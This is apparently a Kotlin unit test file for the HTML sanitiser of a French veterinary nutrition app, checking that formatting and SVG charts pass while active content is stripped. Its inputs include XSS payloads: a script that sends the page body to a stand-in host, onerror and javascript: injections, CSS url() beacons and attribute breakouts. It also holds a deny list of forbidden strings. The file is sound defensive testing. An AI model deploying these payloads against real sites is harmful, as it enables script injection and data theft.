package fr.vetbrain.vetnutri_mp.Export

import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFalse
import kotlin.test.assertNull
import kotlin.test.assertTrue

/** HTML saisi ou importé : la mise en forme passe, rien d'actif ni de distant ne sort. */
class AssainisseurHtmlTest {

    private fun assainir(html: String) = AssainisseurHtml.assainir(html)

    private fun verifier(vararg cas: Pair<String, String>) {
        for ((entree, attendu) in cas) assertEquals(attendu, assainir(entree), "entrée : $entree")
    }

    private fun assertInchange(html: String) = assertEquals(html, assainir(html))

    @Test
    fun miseEnFormeOrdinaireConservee() {
        assertInchange("<p>Donner <b>50 g</b> matin et soir.</p>")
        assertInchange("<ul><li>eau</li><li>croquettes</li></ul>")
        verifier(
            "<table class='t'><tr><td colspan=2>a &amp; b</td></tr></table>" to
                "<table class=\"t\"><tr><td colspan=\"2\">a &amp; b</td></tr></table>",
            "ligne<br/>suite" to "ligne<br />suite",
            "1 < 2 et 3 > 2" to "1 &lt; 2 et 3 > 2"
        )
    }

    @Test
    fun graphiqueSvgDeLApplicationConserve() {
        val svg = "<div style=\"width: 100%; height: 17cm;\">" +
            "<svg width='100%' height='100%' viewBox='0 0 800 400' xmlns='http://www.w3.org/2000/svg' version='1.1'>" +
            "<rect width='800' height='400' fill='white' />" +
            "<line x1='40' y1='360' x2='760' y2='360' stroke='black' stroke-width='1' stroke-dasharray='5,5' />" +
            "<text x='10' y='200' font-family='Arial' font-size='12' text-anchor='middle' " +
            "transform='rotate(-90 10 200)'>Poids (kg)</text>" +
            "<path d='M40,300 L80,280' fill='none' stroke='#4CAF50' stroke-width='2' />" +
            "<circle cx='40' cy='300' r='4' fill='blue' /></svg></div>"
        val propre = assainir(svg)
        val attendus = listOf(
            "<svg ", "viewBox=\"0 0 800 400\"", "xmlns=\"http://www.w3.org/2000/svg\"", "<rect ", "<line ",
            "stroke-dasharray=\"5,5\"", "transform=\"rotate(-90 10 200)\"", "Poids (kg)",
            "<path d=\"M40,300 L80,280\"", "<circle cx=\"40\"", "</svg></div>",
            "style=\"width: 100%; height: 17cm;\""
        )
        for (morceau in attendus) assertTrue(morceau in propre, "$morceau absent de $propre")
    }

    @Test
    fun scriptsEtContenusActifsRetires() {
        val envoi = "<script>fetch('https://exemple.test/?'+document.body.innerHTML)</script>"
        val entete = "<link rel=stylesheet href=//exemple.test/x.css>" +
            "<meta http-equiv=refresh content='0;url=//exemple.test'><base href=//exemple.test>"
        verifier(
            "<p>avant</p>$envoi<p>après</p>" to "<p>avant</p><p>après</p>",
            "a<SCRIPT src=//exemple.test/x.js></SCRIPT>b" to "ab",
            "<style>table{display:none}</style>texte" to "texte",
            "<iframe src='https://exemple.test'></iframe>" to "",
            "<script>jamais fermé" to "",
            "<!-- <script>x</script> -->fin" to "fin",
            "<a href=\"javascript:alert(1)\">ici</a>" to "ici",
            "<svg><foreignObject><body onload='x()'></body></foreignObject>" to "<svg>",
            entete to "",
            "<form action=//exemple.test><input name=a><button>ok</button></form>" to "ok"
        )
    }

    @Test
    fun attributsDangereuxRetires() {
        verifier(
            "<p onclick=\"vol()\" ONMOUSEOVER=vol()>clic</p>" to "<p>clic</p>",
            "<img src=\"https://exemple.test/pixel.gif\" alt=\"x\" onerror=\"vol()\"/>" to "<img alt=\"x\" />",
            "<img src=x onerror=vol()/>" to "<img>",
            "<img src='data:image/png;base64,iVBORw0KGgo='>" to "<img src=\"data:image/png;base64,iVBORw0KGgo=\">",
            "<img src='data:text/html;base64,PHNjcmlwdD4='>" to "<img>",
            "<img src='data:image/svg+xml;base64,PHN2Zz4='>" to "<img>",
            "<rect fill=\"url(https://exemple.test/#a)\" />" to "<rect />",
            "<svg xmlns=\"http://exemple.test/autre\">" to "<svg>"
        )
        // Une image distante se charge aussi sans url( : image-set("…").
        val styles = listOf(
            "background-image:image-set(\"https://exemple.test/p.png\" 1x)",
            "background:IMAGE-SET( \"//exemple.test/p.png\" 1x)",
            "background:url(https://exemple.test/p.gif)",
            "background:u\\rl(//exemple.test)",
            "width: expression(alert(1))",
            "background:&#117;rl(//exemple.test)"
        )
        for (style in styles) {
            val guillemet = if ('"' in style) '\'' else '"'
            verifier("<div style=$guillemet$style$guillemet>x</div>" to "<div>x</div>")
        }
    }

    @Test
    fun aucuneBaliseNiAttributHorsListeNeSort() {
        val entrees = listOf(
            "<p title=\"x\" id=a data-x=1 style='color:red'>t</p>",
            "<div><object data=x></object><embed src=x><video src=x></video></div>",
            "<p \"><script>alert(1)</script>",
            "<p a='>'><img src=x onerror=alert(1)>",
            "<<script>alert(1)</script>",
            "<p style='color:red' onclick=alert(1) style='x:url(//e)'>t</p>"
        )
        val interdits = listOf(
            "<script", "onerror", "onclick", "onload", "javascript:", "<object", "<embed", "<video", "url(", "http"
        )
        for (entree in entrees) {
            val propre = assainir(entree).lowercase()
            for (interdit in interdits) {
                assertFalse(interdit in propre, "« $interdit » dans « $propre » (entrée : $entree)")
            }
        }
    }

    @Test
    fun baliseJamaisFermeeDevientDuTexte() {
        val propre = assainir("avant <img src='x' onerror='alert(1)'")
        assertTrue(propre.startsWith("avant &lt;img"), propre)
        assertFalse('<' in propre, propre)
    }

    @Test
    fun couleurDUnTexteControlee() {
        assertEquals("#ff0000", AssainisseurHtml.couleurSure("#ff0000"))
        assertEquals("red", AssainisseurHtml.couleurSure(" red "))
        assertEquals("rgb(10, 20, 30)", AssainisseurHtml.couleurSure("rgb(10, 20, 30)"))
        assertNull(AssainisseurHtml.couleurSure(null))
        assertNull(AssainisseurHtml.couleurSure("red'><img src=x onerror=alert(1)>"))
        assertNull(AssainisseurHtml.couleurSure("red; background:url(//exemple.test)"))
    }

    @Test
    fun blocHtmlBrutEtCouleurAssainisDansUneSection() {
        val piege = TextFormatting(color = "red'><img src=x onerror=vol()>")
        val contenu = RichTextContent(
            blocks = listOf(
                TextBlock.RawHtml(id = "1", html = "<p>ok</p><script>vol()</script>"),
                TextBlock.Paragraph(id = "2", text = "rouge", formatting = piege)
            )
        )
        val html = HtmlSectionParser.parseContentToHtml(contenu)
        assertTrue("<p>ok</p>" in html)
        assertFalse("script" in html)
        assertFalse("onerror" in html)
        assertTrue("<p>rouge</p>" in html, html)
    }
}
